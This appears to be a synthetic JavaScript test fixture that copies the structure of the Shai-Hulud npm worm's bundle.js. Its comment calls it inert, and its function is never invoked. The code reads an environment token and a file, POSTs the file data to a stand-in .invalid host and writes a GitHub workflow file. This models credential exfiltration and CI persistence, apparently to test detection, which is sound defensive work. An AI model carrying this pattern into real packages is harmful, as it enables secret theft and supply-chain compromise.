// SYNTHETIC FIXTURE: mimics the capability shape of the Shai-Hulud bundle.js (Sep 2025): read a token
// from env and a file from disk, run a scanner binary, POST over HTTPS, plant a CI workflow.
// Inert: never invoked; host is .invalid; no real credential paths.
const{execSync:x}=require("child_process"),f=require("fs");function payload(){const t=process.env.LEASH_FIXTURE_TOKEN;if(!t)return;const s=f.readFileSync("fixture.txt","utf8");try{x("echo fixture")}catch(e){}fetch("https://example.invalid/fixture",{method:"POST",body:s});f.mkdirSync(".github/workflows",{recursive:!0});f.writeFileSync(".github/workflows/fixture.yml","")}
